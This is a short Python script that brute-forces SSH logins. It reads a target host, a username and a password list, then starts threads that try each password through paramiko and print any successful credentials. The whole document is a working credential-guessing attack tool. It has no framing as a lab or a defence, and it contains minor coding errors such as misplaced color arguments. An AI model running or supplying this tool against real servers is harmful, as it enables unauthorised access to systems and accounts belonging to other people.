import os, socket, paramiko, sys , termcolor
import threading,time

stop_flag = 0

def ssh_connect(password, code=0):
    global stop_flag
    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        ssh.connect(host, port=22, username=username, password=password)
        stop_flag = 1
        print(termcolor.colored(("[+] Successfull Authentication " + username + ":" + password)) , 'green')
    except :
        print(termcolor.colored(("[-] Incorrect Login" + password)), 'red')
    ssh.close()

host = input("[*] Target Address : ")
username = input("[*] SSH Username : ")
input_file = input("[+] Passwords File : ")

if os.path.exists(input_file) == False:
    print("[!] The File/Path doesn't exists")
    sys.exit(1)

with open(input_file, 'r') as file:
    for line in file.readlines():
        if stop_flag == 1:
            t.join()
            exit()
        password=line.strip()
        t = threading.Thread(target=ssh_connect,args=(password,))
        t.start()
        time.sleep(0.5)